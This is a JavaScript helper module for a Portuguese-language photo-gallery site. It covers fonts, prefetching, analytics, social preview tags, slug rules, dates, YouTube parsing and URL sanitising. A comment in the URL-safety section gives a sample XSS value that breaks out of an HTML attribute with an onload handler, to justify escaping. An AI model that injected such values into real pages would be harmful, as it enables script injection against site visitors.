// O idSuffix ficou na assinatura por compatibilidade: já não há id de SVG.
/**
 * @param {string} idSuffix
 * @param {string} [label]
 */
export function igCreditButtonHTML(idSuffix, label = 'Marque-me') {
  return `
    <a href="https://instagram.com/lucafchala" target="_blank" rel="noopener" class="ig-credit-btn">
      <span class="ig-credit-icon">
        <svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" width="16" height="16" fill="none" stroke="currentColor" stroke-width="1.5" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="3" y="3" width="18" height="18" rx="5"/><circle cx="12" cy="12" r="4"/><line x1="17.5" y1="6.5" x2="17.51" y2="6.5"/></svg>
      </span>
      <span class="ig-credit-text">${label}: <strong>@lucafchala</strong></span>
    </a>`;
}

// ---------------------------------------------------------------------------
// Inter servido pela própria origem (#131)
// ---------------------------------------------------------------------------
// Vinha do Google Fonts: um CSS de fonts.googleapis.com e os WOFF2 de
// fonts.gstatic.com, em TODA página — o IP de cada visitante ia para um
// terceiro no exterior, e a CSP precisava de duas origens a mais. Hoje os
// arquivos saem de /fonts/ (bytes em src/content/fonts.js, gerado por
// `npm run build:fonts`) e as duas origens saíram da CSP.
//
// Uma função só para o @font-face, chamada no <style> de todas as páginas: o
// par caminho/faixa não pode ser copiado em dez arquivos e divergir num deles.
// `font-weight: 100 900` porque o arquivo é VARIÁVEL — um só serve os pesos
// 300 a 700 que as páginas usam. `swap`: o texto aparece na fonte do sistema
// enquanto o arquivo chega, em vez de ficar invisível.
export function fontFaceCSS() {
  return facesCSS(FONTS.filter(f => f.family === 'Inter'));
}

// As fontes da apresentação de um álbum (v3.3): Open Sans (títulos e textos,
// a mais parecida com a do Colégio Santa Cruz) e Caveat no estilo "álbum de
// recordação". Usadas pelo álbum e pelas outras páginas com a cara dele; o
// browser só baixa a face que a página de fato usa.
export function fontFaceAlbumCSS() {
  return facesCSS(FONTS.filter(f => f.family !== 'Inter'));
}

/** @param {typeof FONTS} faces */
function facesCSS(faces) {
  return faces.map(f =>
    `@font-face{font-family:'${f.family}';font-style:${f.style};font-weight:100 900;font-display:swap;` +
    `src:url(${f.path}) format('woff2');unicode-range:${f.unicodeRange}}`,
  ).join('\n');
}

// Preload só da face normal: é a que TODA página usa já no primeiro texto. O
// itálico aparece em poucas páginas e o browser o busca sozinho quando um
// <em> precisar.
//
// `crossorigin` é obrigatório mesmo sendo a mesma origem: fonte é SEMPRE
// buscada em modo CORS, e um preload sem o atributo fica num pool separado —
// o browser baixaria o arquivo duas vezes e ainda avisaria no console.
export function fontPreloadHTML() {
  const normal = FONTS.find(f => f.family === 'Inter' && f.style === 'normal');
  return normal ? `<link rel="preload" href="${normal.path}" as="font" type="font/woff2" crossorigin>` : '';
}

/**
 * Navegação fluida nas páginas do álbum (v3.8.3): a troca de página com uma
 * transição curta (View Transitions, sem JS) e o prefetch da página que a
 * pessoa já está tocando ou com o mouse em cima ("moderate": hover de 200 ms
 * ou toque). Só "prefetch" (baixa o HTML, não executa): a contagem de
 * aberturas ignora "Sec-Purpose: prefetch" (contaAberturaDaGaleria).
 * @param {string} nonce
 */
export function navegacaoFluidaHTML(nonce) {
  const regras = { prefetch: [{ where: { and: [{ href_matches: '/*' }, { not: { href_matches: '/api/*' } }, { not: { href_matches: '/dashboard*' } }, { not: { href_matches: '*/baixar/*' } }, { not: { href_matches: '/f/*' } }, { not: { href_matches: '/sair' } }] }, eagerness: 'moderate' }] };
  // v3.9.4: resposta NO TOQUE (antes a página ficava parada até o HTML novo
  // chegar): uma barra no topo e o cartão tocado esmaecido. Só para link
  // interno de página (nunca foto, download, API ou nova aba); "pageshow"
  // limpa ao voltar pelo histórico (bfcache).
  const toque = `(function(){var h=document.documentElement;addEventListener('click',function(e){if(e.defaultPrevented||e.button||e.metaKey||e.ctrlKey||e.shiftKey||e.altKey)return;var a=e.target&&e.target.closest?e.target.closest('a[href]'):null;if(!a||(a.target&&a.target!=='_self')||a.hasAttribute('download'))return;var u=new URL(a.href,location.href);if(u.origin!==location.origin||(u.pathname===location.pathname&&u.search===location.search)||u.pathname.indexOf('/f/')===0||u.pathname.indexOf('/api/')===0||u.pathname.indexOf('/baixar/')>=0)return;var b=document.getElementById('nav-carrega');if(!b){b=document.createElement('div');b.id='nav-carrega';b.setAttribute('aria-hidden','true');document.body.appendChild(b)}var v=document.querySelector('[data-nav-alvo]');if(v)v.removeAttribute('data-nav-alvo');a.setAttribute('data-nav-alvo','');h.classList.add('navegando')});addEventListener('pageshow',function(){h.classList.remove('navegando')})})();`;
  return `<style>@view-transition{navigation:auto}@media (prefers-reduced-motion:reduce){@view-transition{navigation:none}}
#nav-carrega{position:fixed;left:0;right:0;top:0;height:3px;z-index:2147483646;pointer-events:none;background:#f9de4b;transform-origin:0 50%;transform:scaleX(0);opacity:0}
html.navegando #nav-carrega{opacity:1;animation:nav-carrega 6s cubic-bezier(.1,.7,.2,1) forwards}
html.navegando [data-nav-alvo]{opacity:.55;transition:opacity .12s ease-out}
@keyframes nav-carrega{from{transform:scaleX(.12)}to{transform:scaleX(.94)}}
@media (prefers-reduced-motion:reduce){html.navegando #nav-carrega{animation:none;transform:scaleX(.6)}}</style>
  ${nonce ? `<script type="speculationrules" nonce="${escape(nonce)}">${JSON.stringify(regras)}</script><script nonce="${escape(nonce)}" data-nav>${toque}</script>` : ''}`;
}

export function photoPreconnectHTML() {
  return '<link rel="preconnect" href="https://lh3.googleusercontent.com">';
}

// Beacon da Web Analytics da Cloudflare. Era a MESMA linha copiada na galeria e
// na página de projeto; virou função porque a correção abaixo precisava valer
// nas duas, e uma delas ficaria para trás — foi assim que o leitor de cookie de
// sessão divergiu.
//
// `escape()` além do `<`: o atributo é delimitado por ASPA SIMPLES e
// `JSON.stringify` não escapa `'`. Um token com apóstrofo fechava o atributo e
// o resto virava marcação. O token é secret do dono (CF_ANALYTICS_TOKEN), não
// entrada de visitante — mas um sink de HTML não deve depender de quem escreve
// o valor, e a função escapa uma vez para os dois chamadores.
/**
 * @param {string|null} token
 * @param {string} [nonce]
 */
export function analyticsBeaconHTML(token, nonce = '') {
  if (!token) return '';
  const cfg = JSON.stringify({ token: String(token) }).replace(/</g, '\\u003c');
  return `<script nonce="${escape(nonce)}" defer src="https://static.cloudflareinsights.com/beacon.min.js" data-cf-beacon='${escape(cfg)}'></script>`;
}

// ---------------------------------------------------------------------------
// Cartão de pré-visualização do link (WhatsApp, Telegram, Instagram, Discord…)
// ---------------------------------------------------------------------------
// É por WhatsApp que um link de evento se espalha, e o que o destinatário vê
// antes de tocar é este cartão — não a página. Um bloco só, compartilhado por
// todas as páginas públicas, porque o conjunto de tags só funciona junto: em
// seis <head> separados eles divergiam (a página de projeto não tinha nem
// `<meta name="description">`; nenhuma tinha `og:site_name` ou dimensão de
// imagem).
//
// O que cada tag resolve, do ponto de vista do scraper:
//
//   og:image:width/height — decide entre o cartão GRANDE (foto no topo,
//     ocupando a largura da bolha) e a miniatura quadradinha ao lado do texto.
//     Sem as dimensões declaradas o WhatsApp precisa baixar a imagem para
//     medir, e quando o download é lento ou falha ele cai na miniatura. Por
//     isso `ogImageFor()` recorta em 1200×630 fixo: assim as dimensões são
//     CONHECIDAS na hora de renderizar o HTML, não um chute.
//   og:site_name/og:locale — a linha de origem do cartão e o idioma.
//   twitter:* — Twitter/X e o Discord ignoram parte das og: e leem estas.
//   name="description" — o mesmo texto serve ao resultado de busca; separar os
//     dois só criava a chance de um envelhecer sem o outro.
export const SITE_NAME = 'fotos · Luca F. Chala';

// A MESMA pessoa em todos os subdomínios: o `@id` é o que o buscador usa para
// juntar o JSON-LD daqui com o da home (lucafchala.com declara este Person,
// com as redes em `sameAs`). Sem o `@id`, cada página falava de "um Luca F.
// Chala" sem nome de entidade e o Google tratava como autores diferentes — é
// o que impede a busca pelo nome de ligar o site de fotos ao resto.
// O `name` também é o de lá, por extenso (6.18.2): com o mesmo `@id` e outro
// nome, o buscador recebia duas versões da mesma pessoa.
// Mudar o `@id` ou o nome aqui exige mudar em lucafchala.com e keys.lucafchala.com.
export const PERSON_ID = 'https://lucafchala.com/#person';
export const PERSON_LD = {
  '@type': 'Person',
  '@id': PERSON_ID,
  name: 'Luca Ferriani Chala',
  url: 'https://lucafchala.com/',
};
/**
 * A mesma pessoa com os outros nomes e as redes, para as páginas que falam dela
 * (a home e /sobre): partes do nome e o @ são o que as pessoas digitam na
 * busca. Fica fora do PERSON_LD porque a galeria o repete em cada foto.
 * O GitHub não entra: a CI só aceita no site o link de código-fonte do rodapé.
 * lucafchala.com já o declara, com este mesmo `@id`.
 */
export const PERSON_LD_COMPLETO = {
  ...PERSON_LD,
  alternateName: ['Luca F. Chala', 'Luca Chala', 'Luca Ferriani', 'lucafchala', '@lucafchala'],
  sameAs: ['https://lucafchala.com/', 'https://www.instagram.com/lucafchala', 'https://www.linkedin.com/in/lucafchala'],
};

// 1200×630 (proporção 1.91:1) é o formato que Facebook, WhatsApp, LinkedIn e
// Telegram esperam do cartão grande. Também é o tamanho exato do PNG servido
// em /og-coming-soon.png, então a mesma constante serve aos dois casos.
export const OG_IMAGE_W = 1200;
export const OG_IMAGE_H = 630;
export const OG_PADRAO_URL = 'https://fotos.lucafchala.com/og-padrao.png';

// Capa do evento no tamanho e no recorte do cartão. O `-c` do lh3 recorta em
// vez de encaixar (o scraper recortaria de qualquer jeito, mas aí sem saber
// as dimensões de antemão). URL que não é do lh3 volta intacta e sem
// dimensões — servir uma medida chutada é pior que omitir.
/**
 * @param {string|null|undefined} url
 * @returns {{ url: string, width: number, height: number }}
 */
export function ogImageFor(url) {
  const safe = safeUrl(url);
  if (!safe) return { url: '', width: 0, height: 0 };
  const m = safe.match(/^(https:\/\/lh3\.googleusercontent\.com\/d\/[\w-]+)(=.*)?$/);
  return m
    ? { url: `${m[1]}=w${OG_IMAGE_W}-h${OG_IMAGE_H}-c`, width: OG_IMAGE_W, height: OG_IMAGE_H }
    : { url: safe, width: 0, height: 0 };
}

// Corta no espaço, não no meio da palavra — o cartão é lido de relance, e
// "Formatura da turma de Engenh…" custa mais atenção que a frase inteira uma
// palavra mais curta. Volta ao corte seco se a última palavra for longa
// demais (senão uma URL colada na descrição comeria metade do limite).
/**
 * @param {unknown} str
 * @param {number} max
 */
export function truncateText(str, max) {
  const s = String(str ?? '').replace(/\s+/g, ' ').trim();
  if (max <= 1 || s.length <= max) return s.slice(0, Math.max(max, 0));
  const cut = s.slice(0, max - 1);
  const sp = cut.lastIndexOf(' ');
  const base = sp > max * 0.6 ? cut.slice(0, sp) : cut;
  return `${base.replace(/[\s.,;:—-]+$/, '')}…`;
}

// Descrição do cartão: os FATOS primeiro, o texto livre depois. O WhatsApp
// mostra cerca de duas linhas antes de cortar, então "15 de janeiro de 2026 ·
// Em colaboração com o Colégio X" precisa vir antes da descrição do projeto —
// invertido, o que sobra na tela é o começo de um parágrafo genérico.
/**
 * @param {(string|false|null|undefined)[]} facts
 * @param {string} [text]
 * @param {number} [max]
 */
export function previewDescription(facts, text = '', max = 200) {
  const head = facts.filter(Boolean).map(f => String(f).trim()).filter(Boolean).join(' · ');
  const rest = String(text || '').trim();
  if (!head) return truncateText(rest, max);
  // Menos de 40 caracteres sobrando não cabe frase — melhor a linha de fatos
  // limpa que um " — Fotografias fei…" pendurado nela.
  const room = max - head.length - 3;
  if (!rest || room < 40) return truncateText(head, max);
  return `${head} — ${truncateText(rest, room)}`;
}

// Bloco completo de meta tags do cartão. `image` sem `width`/`height` sai sem
// as dimensões e o cartão vira `summary` (miniatura) — o scraper decide, e
// prometer 1200×630 de uma imagem de tamanho desconhecido é pior que não
// prometer nada.
/**
 * @param {{
 *   title: string, description: string, url: string,
 *   type?: string, image?: string, imageAlt?: string,
 *   imageWidth?: number, imageHeight?: number, siteName?: string,
 * }} meta
 */
export function socialMetaHTML({
  title, description, url, type = 'website',
  image = '', imageAlt = '', imageWidth = 0, imageHeight = 0, siteName = SITE_NAME,
}) {
  if (!image) {
    image = OG_PADRAO_URL;
    imageWidth = OG_IMAGE_W;
    imageHeight = OG_IMAGE_H;
    imageAlt = imageAlt || SITE_NAME;
  }
  const desc = truncateText(description, 300);
  const big = !!image && imageWidth > 0 && imageHeight > 0;
  const alt = imageAlt || title;
  const imageTags = image
    ? `
  <meta property="og:image" content="${escape(image)}">
  <meta property="og:image:secure_url" content="${escape(image)}">${big ? `
  <meta property="og:image:width" content="${imageWidth}">
  <meta property="og:image:height" content="${imageHeight}">` : ''}
  <meta property="og:image:alt" content="${escape(alt)}">
  <meta name="twitter:image" content="${escape(image)}">
  <meta name="twitter:image:alt" content="${escape(alt)}">`
    : '';
  return `<meta name="description" content="${escape(desc)}">
  <meta property="og:site_name" content="${escape(siteName)}">
  <meta property="og:locale" content="pt_BR">
  <meta property="og:type" content="${escape(type)}">
  <meta property="og:title" content="${escape(title)}">
  <meta property="og:description" content="${escape(desc)}">
  <meta property="og:url" content="${escape(url)}">${imageTags}
  <meta name="twitter:card" content="${big ? 'summary_large_image' : 'summary'}">
  <meta name="twitter:title" content="${escape(title)}">
  <meta name="twitter:description" content="${escape(desc)}">`;
}

// Caminhos de UM segmento que o roteador (src/index.js) atende ANTES da rota de
// projeto, que é a última. Um projeto com um destes slugs era aceito pelo
// painel e ficava inalcançável em silêncio: o card da galeria levava para
// `/sobre` e abria a página Sobre. `api` e `cdn-cgi` não colidem com rota
// nenhuma hoje, mas são prefixos de infraestrutura (a Cloudflare intercepta
// `/cdn-cgi/` na borda) — um projeto ali seria armadilha para a próxima rota.
//
// A lista NÃO é mantida à mão contra o roteador: `tests/index.test.js` lê as
// rotas fixas de src/index.js e reprova se alguma ficar de fora daqui — regra
// escrita duas vezes só vale se um teste afirmar que as duas concordam.
export const RESERVED_SLUGS = new Set([
  'dashboard', 'suporte', 'privacidade', 'termos', 'legal', 'compliance',
  'sobre', 'equipamentos', 'api', 'cdn-cgi',
  // Entrada e saída da editora do álbum, no domínio dele (v3.8.1).
  'entrar', 'sair',
  // A página "Mandar suas fotos" no domínio do álbum (v4.0.0): /enviar.
  'enviar',
  // As páginas de ajuda do álbum (v3.9.0): entrenos2026.com/ajuda; e a
  // "Turma em números" (v3.9.1): entrenos2026.com/numeros.
  'ajuda', 'numeros',
  // A prestação de contas das doações (v6.11.0).
  'contas',
  // A página dos pedidos de acesso (v6.3.0): entrenos2026.com/acesso.
  'acesso',
  // Prefixos de rota de dois níveis (/galeria/<slug>, /vendor/<arquivo>):
  // um projeto com esse slug não quebraria nada hoje, mas ocuparia um nome
  // que é da estrutura do site.
  'galeria', 'vendor', 'fonts',
]);

/**
 * @param {unknown} slug
 */
export function validateSlug(slug) {
  return typeof slug === 'string' && slug.length <= 60
    && /^[a-z0-9][a-z0-9-]*[a-z0-9]$|^[a-z0-9]$/.test(slug)
    && !RESERVED_SLUGS.has(slug);
}

export function generateId() {
  return Array.from(crypto.getRandomValues(new Uint8Array(16)))
    .map(b => b.toString(16).padStart(2, '0'))
    .join('');
}

/**
 * @param {string|null|undefined} dateStr
 * @returns {string}
 */
export function formatDatePT(dateStr) {
  if (!dateStr) return '';
  const parts = dateStr.split('-');
  if (parts.length !== 3) return dateStr;
  const [year, month, day] = parts;
  const months = [
    'janeiro', 'fevereiro', 'março', 'abril', 'maio', 'junho',
    'julho', 'agosto', 'setembro', 'outubro', 'novembro', 'dezembro',
  ];
  // Number.isInteger, e não só a faixa: `parseInt('ab', 10)` é NaN, e NaN
  // reprova as DUAS comparações (`NaN < 1` e `NaN > 12` são ambas falsas), então
  // a data malformada atravessava o portão e saía como "NaN de undefined de
  // 2026" na página do projeto. Comparação com NaN nunca é a guarda que parece.
  const m = parseInt(month, 10);
  const d = parseInt(day, 10);
  if (!Number.isInteger(m) || m < 1 || m > 12 || !Number.isInteger(d)) return dateStr;
  return `${d} de ${months[m - 1]} de ${year}`;
}

/**
 * Data curta para os rótulos visíveis: "27 Out 2026" (dia, mês abreviado com
 * a primeira letra maiúscula e sem ponto, ano; escolha do dono, 18/11/2026). Mesma regra de entrada de formatDatePT, que
 * continua sendo a que alimenta título de SEO e meta description: esta aqui
 * só desenha o que a pessoa lê no cartão, no projeto e na galeria.
 * @param {string|null|undefined} dateStr
 * @returns {string}
 */
export function formatDateCurta(dateStr) {
  if (!dateStr) return '';
  const parts = dateStr.split('-');
  if (parts.length !== 3) return dateStr;
  const [year, month, day] = parts;
  const meses = ['Jan', 'Fev', 'Mar', 'Abr', 'Mai', 'Jun', 'Jul', 'Ago', 'Set', 'Out', 'Nov', 'Dez'];
  const m = parseInt(month, 10);
  const d = parseInt(day, 10);
  if (!Number.isInteger(m) || m < 1 || m > 12 || !Number.isInteger(d)) return dateStr;
  return `${d} ${meses[m - 1]} ${year}`;
}

// O runtime do Workers roda em UTC, e o dono e os visitantes estão em São
// Paulo (#192). Data "de hoje" e hora de e-mail calculadas em UTC erravam o
// dia a partir das 21:00: um trabalho prometido para o dia 25 virava
// "Atrasado" na noite do próprio dia 25, e o e-mail das 22:30 dizia 01:30 do
// dia seguinte. O workerd tem ICU completo; o fuso vem do Intl, não de conta.
export const FUSO_DONO = 'America/Sao_Paulo';

/**
 * A data de hoje em São Paulo, no formato AAAA-MM-DD (o mesmo de `date` e
 * `promisedDate`, então comparar como texto é comparar datas). O painel tem
 * uma cópia no cliente, presa a esta por `describe('pares cliente/servidor')`.
 * @param {Date} [agora]
 */
export function hojeEmSaoPaulo(agora = new Date()) {
  return new Intl.DateTimeFormat('en-CA', { timeZone: FUSO_DONO, year: 'numeric', month: '2-digit', day: '2-digit' }).format(agora);
}

/**
 * O dia `n` dias antes de `dia` ('AAAA-MM-DD' → 'AAAA-MM-DD'; n negativo vai
 * para a frente). Conta em dias de CALENDÁRIO, por texto, sem fuso: a série de
 * métricas é indexada pelo dia de São Paulo já calculado, e misturar Date com
 * fuso aqui faria um dia "pular" na virada do horário de verão de outro país.
 * Meio-dia UTC como âncora: longe de qualquer meia-noite.
 * @param {string} dia
 * @param {number} n
 */
export function diaMenos(dia, n) {
  const t = Date.parse(dia + 'T12:00:00Z');
  if (!Number.isFinite(t)) return '';
  return new Date(t - n * 86400000).toISOString().slice(0, 10);
}

/**
 * Data e hora de São Paulo para os e-mails, com o fuso escrito ("BRT").
 * Vazio para data ilegível, em vez de "Invalid Date".
 * @param {string|number|Date} [quando]
 */
export function dataHoraBR(quando = new Date()) {
  const d = new Date(quando);
  if (!Number.isFinite(d.getTime())) return '';
  return d.toLocaleString('pt-BR', { timeZone: FUSO_DONO, timeZoneName: 'short' });
}

// Canonical event ordering: pinned first, then most recent by date
// (falling back to createdAt). Shared by the public gallery and the
// dashboard so the two never drift apart.
/**
 * @param {Evento} e
 */
export function eventTime(e) {
  return e.date ? new Date(e.date).getTime() : new Date(e.createdAt || 0).getTime();
}

// Ano de um projeto, para o rótulo da galeria e a trilha da página. Vazio
// quando não há data utilizável: `new Date(0).getFullYear()` era 1970, e um
// evento sem `date` nem `createdAt` (restauração, dado legado) saía com "1970"
// na galeria, no breadcrumb e no JSON-LD (#196). Um lugar só decide, para a
// galeria e a página não voltarem a discordar sobre qual campo vem antes.
/**
 * @param {Evento} e
 * @returns {string} 'AAAA' ou ''
 */
export function eventYear(e) {
  if (typeof e.date === 'string' && /^\d{4}-/.test(e.date)) return e.date.slice(0, 4);
  for (const v of [e.createdAt, e.updatedAt]) {
    if (!v) continue;
    const t = new Date(v).getTime();
    if (Number.isFinite(t) && t > 0) return String(new Date(t).getUTCFullYear());
  }
  return '';
}

/**
 * @param {Evento[]} events
 */
export function sortEvents(events) {
  return [...events].sort((a, b) => {
    if (a.pinned && !b.pinned) return -1;
    if (!a.pinned && b.pinned) return 1;
    return eventTime(b) - eventTime(a);
  });
}

// Request a resized variant of a Google-Drive-hosted thumbnail so the gallery
// grid loads small images instead of full-resolution originals. Non-Drive URLs
// (or URLs we don't recognise) are returned untouched. The original files in
// Drive are never altered.
//
// `webp` acrescenta `-rw`, a opção do lh3 que devolve WebP. Ela NÃO é usada
// sozinha em nenhum `src`: só dentro de um `<source type="image/webp">`, onde
// um navegador sem WebP nunca chega a pedir a URL. Assim o formato não depende
// de o Google acertar a negociação por `Accept` — a decisão é do browser, antes
// da requisição existir.
/**
 * @param {string} url
 * @param {number} width
 * @param {{ webp?: boolean }} [opts]
 */
export function sizedDriveThumb(url, width, { webp = false } = {}) {
  if (!url || typeof url !== 'string') return url || '';
  const m = url.match(/^(https:\/\/lh3\.googleusercontent\.com\/d\/[\w-]+)(=.*)?$/);
  return m ? `${m[1]}=w${width}${webp ? '-rw' : ''}` : url;
}

// Lista de candidatos para `srcset`, uma entrada por largura. O descritor `w`
// bate exatamente com o `=wN` pedido ao lh3, então o browser escolhe sabendo o
// tamanho real do arquivo — sem isso o `sizes` não tem o que comparar.
//
// Devolve STRING VAZIA para URL que não é do lh3, em vez de inventar
// candidatos. Um `srcset` com larguras que o host não respeita faria o browser
// baixar o mesmo arquivo achando que escolheu — pior que não ter `srcset`, que
// é o caso em que o `src` sozinho já está correto. Mesma regra de
// sizedDriveThumb(): o que não reconhecemos passa intacto.
/**
 * @param {string} url
 * @param {number[]} widths
 * @param {{ webp?: boolean }} [opts]
 * @returns {string} `"<url>=w300 300w, <url>=w600 600w"` ou `''`
 */
export function driveSrcset(url, widths, { webp = false } = {}) {
  if (!url || typeof url !== 'string') return '';
  if (!/^https:\/\/lh3\.googleusercontent\.com\/d\/[\w-]+(=.*)?$/.test(url)) return '';
  return widths.map(w => `${sizedDriveThumb(url, w, { webp })} ${w}w`).join(', ');
}

// Coerce a URL to https and reject script-executing schemes. href/src are
// script sinks — drop javascript:/data:/anything non-https.
/**
 * @param {unknown} url
 */
export function toHttps(url) {
  if (typeof url !== 'string') return ''; // was: threw on non-string (e.g. a number from a backup)
  const u = url.startsWith('http://') ? 'https://' + url.slice(7) : url;
  return /^https:\/\//i.test(u) ? u : '';
}

// Render-time guard for href/src values. toHttps() sanitizes on write, but
// stored data can predate that or bypass it (a restored backup merged
// verbatim), and escape() alone does NOT stop `javascript:` in an href — it
// only escapes the surrounding quotes.
//
// ATENÇÃO — allowlist de ESQUEMA, não escape de HTML: a URL crua pode conter
// aspas (`https://x/" onload="alert(1)`). Em atributo HTML componha as duas:
// escape(safeUrl(x)) — safeUrl mata `javascript:`, escape mata a quebra de
// atributo. Em atribuição de propriedade (el.href = x) safeUrl basta.
/**
 * @param {unknown} url
 */
export function safeUrl(url) {
  return toHttps(url);
}

// ID de vídeo do YouTube a partir do que o dono colar no painel: link de
// watch, youtu.be, shorts, embed (inclusive youtube-nocookie) ou o próprio ID.
// Guarda-se só o ID, e as páginas montam as URLs com host fixo — nada do que
// foi colado chega a um href ou src. Qualquer outra coisa vira ''.
const YT_ID = /^[A-Za-z0-9_-]{11}$/;
const YT_HOSTS = new Set(['youtube.com', 'www.youtube.com', 'm.youtube.com', 'music.youtube.com',
  'youtu.be', 'www.youtube-nocookie.com', 'youtube-nocookie.com']);
/**
 * @param {unknown} v
 * @returns {string}
 */
export function youtubeIdFrom(v) {
  const s = String(v ?? '').trim();
  if (YT_ID.test(s)) return s;
  let u;
  try { u = new URL(/^[a-z]+:\/\//i.test(s) ? s : `https://${s}`); } catch { return ''; }
  if (u.protocol !== 'https:' && u.protocol !== 'http:') return '';
  if (!YT_HOSTS.has(u.hostname.toLowerCase())) return '';
  const partes = u.pathname.split('/').filter(Boolean);
  const id = u.hostname.toLowerCase() === 'youtu.be'
    ? partes[0]
    : partes[0] === 'watch' || partes.length === 0
      ? u.searchParams.get('v')
      : ['shorts', 'embed', 'live', 'v'].includes(partes[0]) ? partes[1] : null;
  return id && YT_ID.test(id) ? id : '';
}

// Os vídeos além da capa (#209), em `youtubeMais`: [{ id, vertical }]. Campo
// NOVO ao lado de `youtubeId`, e não uma lista no lugar dele, de propósito: o
// deploy reverte sozinho quando o smoke reprova, e a versão anterior continua
// lendo `youtubeId` e ignorando o resto — com a capa virando lista, uma
// reversão apagaria o vídeo de capa de todo projeto que o tivesse.
//
// Aceita o que o painel manda (links colados, um por linha, com " vertical"
// opcional no fim) e o que já está gravado ({ id, vertical }), então serve
// também ao restore. Link de Shorts é vertical sem precisar dizer: o YouTube
// não informa a proporção sem a API, mas o formato do link informa.
export const MAX_VIDEOS_EXTRAS = 5;

// Playlist do YouTube em `youtubeMais`: { id: <ID da lista>, vertical: false,
// lista: true }. O ID da lista (PL…, UU…, FL…, OL…) tem outro tamanho que o de
// vídeo (11), então uma versão anterior do código — que o deploy pode
// restaurar sozinho — descarta o item em vez de montar um src errado. Só
// entra link que É a lista (`/playlist?list=` ou `/embed/videoseries?list=`)
// ou o próprio ID: `watch?v=X&list=Y` segue sendo o vídeo X, como sempre foi.
// Mix automático (RD…) não entra: o player embutido não o toca.
const YT_LISTA = /^(?:PL|UU|FL|OL)[A-Za-z0-9_-]{10,60}$/;
/**
 * @param {unknown} v
 * @returns {string}
 */
export function youtubeListaIdFrom(v) {
  const s = String(v ?? '').trim().slice(0, 2048);
  if (YT_LISTA.test(s)) return s;
  let u;
  try { u = new URL(/^[a-z]+:\/\//i.test(s) ? s : `https://${s}`); } catch { return ''; }
  if (u.protocol !== 'https:' && u.protocol !== 'http:') return '';
  const host = u.hostname.toLowerCase();
  if (!YT_HOSTS.has(host) || host === 'youtu.be') return '';
  const partes = u.pathname.split('/').filter(Boolean);
  const ehLista = (partes.length === 1 && partes[0] === 'playlist')
    || (partes.length === 2 && partes[0] === 'embed' && partes[1] === 'videoseries');
  const id = ehLista ? u.searchParams.get('list') : '';
  return id && YT_LISTA.test(id) ? id : '';
}

// Os vídeos além da capa (#209), em `youtubeMais`: [{ id, vertical, lista? }].
// Campo NOVO ao lado de `youtubeId`, e não uma lista no lugar dele, de propósito: o
// deploy reverte sozinho quando o smoke reprova, e a versão anterior continua
// lendo `youtubeId` e ignorando o resto — com a capa virando lista, uma
// reversão apagaria o vídeo de capa de todo projeto que o tivesse.
//
// Aceita o que o painel manda (links colados, um por linha, com " vertical"
// opcional no fim) e o que já está gravado ({ id, vertical, lista? }), então serve
// também ao restore. Link de Shorts é vertical sem precisar dizer: o YouTube
// não informa a proporção sem a API, mas o formato do link informa.
/**
 * @param {unknown} v
 * @returns {{ id: string, vertical: boolean, lista?: true }[]}
 */
export function youtubeMaisFrom(v) {
  const itens = Array.isArray(v) ? v : typeof v === 'string' ? v.split(/\r?\n/) : [];
  /** @type {{ id: string, vertical: boolean, lista?: true }[]} */
  const out = [];
  const vistos = new Set();
  for (const item of itens.slice(0, 50)) {
    if (out.length >= MAX_VIDEOS_EXTRAS) break;
    let id = '';
    let vertical = false;
    let lista = false;
    if (item && typeof item === 'object' && !Array.isArray(item)) {
      const o = /** @type {Record<string, unknown>} */ (item);
      if (o.lista === true) {
        id = typeof o.id === 'string' && YT_LISTA.test(o.id) ? o.id : '';
        lista = !!id;
      } else {
        id = typeof o.id === 'string' && YT_ID.test(o.id) ? o.id : '';
        vertical = o.vertical === true;
      }
    } else if (typeof item === 'string') {
      let s = item.trim().slice(0, 2048);
      const sufixo = s.match(/\s+vertical$/i);
      if (sufixo) { vertical = true; s = s.slice(0, sufixo.index).trim(); }
      id = youtubeListaIdFrom(s);
      if (id) { lista = true; vertical = false; } else {
        id = youtubeIdFrom(s);
        if (/\/shorts\//i.test(s)) vertical = true;
      }
    }
    if (!id || vistos.has(id)) continue;
    vistos.add(id);
    out.push(lista ? { id, vertical: false, lista: true } : { id, vertical });
  }
  return out;
}

// As tags acima do título da página do projeto (`tagsTopo`, texto, uma por
// linha). Duas são do site: `data` e `vídeos` (a data do projeto e "Com
// vídeos"); qualquer outra linha é uma tag de texto livre. A ordem das linhas
// é a ordem na página, e linha omitida some. Campo vazio = o padrão de sempre
// (data e vídeos), então projeto antigo não muda.
export const TAGS_TOPO_MAX = 8;
/**
 * @param {unknown} v
 * @returns {{ tipo: 'data' | 'videos' | 'texto', texto: string }[]}
 */
export function tagsTopoFrom(v) {
  const linhas = (typeof v === 'string' ? v.split(/\r?\n/) : [])
    .map(l => l.replace(/\p{Cc}/gu, '').trim().slice(0, 40)).filter(Boolean).slice(0, TAGS_TOPO_MAX);
  if (!linhas.length) return [{ tipo: 'data', texto: '' }, { tipo: 'videos', texto: '' }];
  return linhas.map(l => {
    const k = l.normalize('NFD').replace(/[\u0300-\u036f]/g, '').toLowerCase();
    return k === 'data' ? { tipo: /** @type {const} */ ('data'), texto: '' }
      : k === 'videos' || k === 'com videos' ? { tipo: /** @type {const} */ ('videos'), texto: '' }
      : { tipo: /** @type {const} */ ('texto'), texto: l };
  });
}

// ---------------------------------------------------------------------------
// Remoção de metadados (EXIF/GPS/XMP) das imagens enviadas
// ---------------------------------------------------------------------------
// Foto de celular carrega GPS, modelo do aparelho, serial e data/hora no EXIF
// — o oposto do que alguém pedindo para SUMIR de uma foto quer entregar de
// brinde no e-mail ao admin (minimização, LGPD art. 6º, III).
//
// Limpeza no servidor, antes do anexo existir. Nenhum formato é recodificado:
// em JPEG/PNG/WebP/GIF a poda é de contêiner (dropar segmentos/chunks/blocos);
// em HEIC/AVIF, onde podar moveria os bytes da imagem, a limpeza é feita
// ZERANDO NO LUGAR (ver `stripHeif`). Em todos, o pixel sai byte a byte igual.
//
// O portão do chamador é a própria capacidade de limpar: se `stripped` voltar
// falso, o anexo não vai. Então ensinar um formato novo aqui abre o portão
// sozinho, sem uma segunda lista de formatos aceitos para divergir em silêncio
// (foi assim que HEIC — o padrão do iPhone — chegou a passar sem limpeza).

// Segmentos JPEG que carregam metadado, não imagem:
// APP1 (EXIF/XMP), APP2 (ICC/FlashPix), APP13 (IPTC/Photoshop) e o comentário.
// APP0 (JFIF) fica: é o que define densidade/aspecto para alguns leitores.
